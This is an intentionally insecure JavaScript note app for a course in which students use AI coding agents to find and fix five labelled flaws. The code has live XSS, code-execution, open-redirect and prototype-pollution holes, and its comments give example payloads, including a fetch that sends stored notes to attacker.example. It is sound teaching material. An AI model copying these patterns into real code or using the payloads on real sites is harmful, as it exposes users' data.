// =============================================================================
//  vuln-notes-training — app.js
//
//  ⚠️  INTENTIONALLY INSECURE TRAINING APPLICATION  ⚠️
//
//  This file contains FIVE deliberately-introduced security vulnerabilities,
//  written for the Bolt IoT Agentic Programming Training course. Students
//  use AI coding agents (Codex CLI, Claude Code, Gemini CLI) to find each
//  vulnerability and patch it.
//
//  Do NOT copy any pattern from this file into production code.
//
//  Each planted issue is marked in the source with the phrase:
//      INTENTIONAL VULNERABILITY for training
//  so that an audit tool — human or AI — can locate them unambiguously.
// =============================================================================


// -----------------------------------------------------------------------------
// ⚠️ INTENTIONAL VULNERABILITY for training — Hardcoded credentials in client
//
// Real-world echo (2025): Lovable and Moltbook both shipped Supabase / API
// keys baked into client-side code. Every visitor could read them via
// "View Source". The code below is the same anti-pattern.
//
// Why it is wrong: anything in this file is downloaded by every visitor and
// readable in DevTools. A "client secret" is a contradiction in terms.
// -----------------------------------------------------------------------------
const CONFIG = {
  ADMIN_PASSWORD: 'hunter2',
  FIREBASE_API_KEY: 'AIzaSyD-DEMO-FAKE-DO-NOT-USE-EVER-9999999',
  STRIPE_SECRET: 'sk_test_FAKE_DO_NOT_USE_DEMO_ONLY',
};


// -----------------------------------------------------------------------------
//  State + storage
// -----------------------------------------------------------------------------
const STORAGE_KEY = 'vuln_notes';
let notes = JSON.parse(localStorage.getItem(STORAGE_KEY) || '[]');
let isAdmin = false;

function saveNotes() {
  localStorage.setItem(STORAGE_KEY, JSON.stringify(notes));
}


// -----------------------------------------------------------------------------
//  Render
// -----------------------------------------------------------------------------
function renderAll() {
  const list = document.getElementById('note-list');
  list.innerHTML = '';
  const visible = notes.filter(n => !n.deleted || isAdmin);
  if (visible.length === 0) {
    list.innerHTML = '<p class="empty">No notes yet. Add one above.</p>';
    return;
  }
  visible.forEach(note => list.appendChild(renderNote(note)));
}

function renderNote(note) {
  const div = document.createElement('div');
  div.className = 'note' + (note.deleted ? ' deleted' : '');

  // ----------------------------------------------------------------
  // ⚠️ INTENTIONAL VULNERABILITY for training — Stored XSS
  //
  // User-supplied note content is interpolated directly into innerHTML.
  // A title or body of, for example,  <img src=x onerror=alert(1)>
  // will execute JavaScript in this page's origin every time the
  // affected note is rendered. The payload is persisted in localStorage,
  // so it fires again on every page reload — i.e. "stored" XSS.
  //
  // Why it is wrong: innerHTML parses HTML; user input must never be
  // treated as HTML unless explicitly sanitised.
  // ----------------------------------------------------------------
  div.innerHTML = `
    <h3>${note.title}</h3>
    <p>${note.body}</p>
    <small>${new Date(note.createdAt).toLocaleString()}</small>
    <button class="del" data-id="${note.id}">Delete</button>
  `;

  div.querySelector('.del').addEventListener('click', () => {
    deleteNote(note.id);
  });

  return div;
}


// -----------------------------------------------------------------------------
//  Note actions
// -----------------------------------------------------------------------------
function addNote(title, body) {
  notes.push({
    id: Date.now() + Math.random(),
    title,
    body,
    createdAt: Date.now(),
    deleted: false,
  });
  saveNotes();
  renderAll();
}

function deleteNote(id) {
  const n = notes.find(x => x.id === id);
  if (n) n.deleted = true;
  saveNotes();
  renderAll();
}


// -----------------------------------------------------------------------------
//  Plain text search (this one is fine)
// -----------------------------------------------------------------------------
function plainSearch(q) {
  const term = q.toLowerCase();
  document.querySelectorAll('.note').forEach(n => {
    const text = n.textContent.toLowerCase();
    n.style.display = text.includes(term) ? '' : 'none';
  });
}


// -----------------------------------------------------------------------------
// ⚠️ INTENTIONAL VULNERABILITY for training — Arbitrary code execution
//
// "Smart search" was meant to let users write a JavaScript expression like
//      note.body.length > 50
// to filter their notes. It is implemented with `new Function(...)`, which
// runs whatever code the user types in the page's origin.
//
// Example exploit input:
//      true; fetch('https://attacker.example/?leak=' + localStorage.getItem('vuln_notes'))
// or simply:
//      true || alert(document.cookie)
//
// Why it is wrong: `eval`, `new Function`, and `setTimeout(string, ...)` all
// turn user input into executable code. They have no place in a UI feature.
// -----------------------------------------------------------------------------
function smartSearch(expr) {
  try {
    const filter = new Function('note', `return (${expr});`);
    document.querySelectorAll('.note').forEach((el, i) => {
      const note = notes[i];
      el.style.display = filter(note) ? '' : 'none';
    });
  } catch (err) {
    alert('Bad expression: ' + err.message);
  }
}


// -----------------------------------------------------------------------------
//  Admin "login" + post-login redirect
// -----------------------------------------------------------------------------
function tryAdminLogin(password) {
  if (password === CONFIG.ADMIN_PASSWORD) {
    isAdmin = true;
    document.body.classList.add('admin');
    renderAll();

    // ----------------------------------------------------------------
    // ⚠️ INTENTIONAL VULNERABILITY for training — Open redirect
    //
    // After login the page reads a "next" URL parameter and redirects
    // there with no validation. An attacker can craft a link such as:
    //
    //   /index.html?next=https://evil.example.com/fake-notes-login
    //
    // and trick the user into landing on a phishing page that mimics
    // this app, harvesting the password they typed there next.
    //
    // Why it is wrong: redirect targets must always be validated against
    // an allowlist or restricted to same-origin paths.
    // ----------------------------------------------------------------
    const next = new URLSearchParams(location.search).get('next');
    if (next) {
      location.href = next;
    }
    return true;
  }
  return false;
}


// -----------------------------------------------------------------------------
// ⚠️ INTENTIONAL VULNERABILITY for training — Prototype pollution
//
// importNotes() merges parsed JSON into a freshly-created object using a
// recursive deep-merge that walks every key, including __proto__. A payload
// such as:
//
//   {"__proto__": {"isAdmin": true}}
//
// pollutes Object.prototype for the rest of the page's lifetime. After the
// import, `({}).isAdmin === true` everywhere in this page — which can grant
// unintended privileges in code that uses object-literal flags.
//
// Why it is wrong: deep-merging untrusted input must guard against the keys
// __proto__, prototype, and constructor, or use Object.create(null) for
// the target.
// -----------------------------------------------------------------------------
function importNotes(jsonString) {
  const incoming = JSON.parse(jsonString);

  function merge(target, source) {
    for (const key in source) {
      if (typeof source[key] === 'object' && source[key] !== null) {
        if (!target[key]) target[key] = {};
        merge(target[key], source[key]);
      } else {
        target[key] = source[key];
      }
    }
  }

  const container = {};
  merge(container, incoming);

  if (Array.isArray(container.notes)) {
    notes = notes.concat(container.notes);
    saveNotes();
    renderAll();
    alert('Imported ' + container.notes.length + ' notes.');
  }
}


// -----------------------------------------------------------------------------
//  Wire up the UI
// -----------------------------------------------------------------------------
document.addEventListener('DOMContentLoaded', () => {
  document.getElementById('add-form').addEventListener('submit', e => {
    e.preventDefault();
    const title = document.getElementById('note-title').value.trim();
    const body = document.getElementById('note-body').value.trim();
    if (!title) return;
    addNote(title, body);
    e.target.reset();
  });

  document.getElementById('search').addEventListener('input', e => {
    plainSearch(e.target.value);
  });

  document.getElementById('smart-search').addEventListener('keydown', e => {
    if (e.key === 'Enter') {
      smartSearch(e.target.value);
    }
  });

  document.getElementById('admin-login').addEventListener('click', () => {
    const pw = prompt('Admin password:');
    if (pw === null) return;
    if (!tryAdminLogin(pw)) {
      alert('Wrong password.');
    }
  });

  document.getElementById('import-form').addEventListener('submit', e => {
    e.preventDefault();
    const json = document.getElementById('import-json').value;
    try {
      importNotes(json);
      e.target.reset();
    } catch (err) {
      alert('Import failed: ' + err.message);
    }
  });

  renderAll();
});
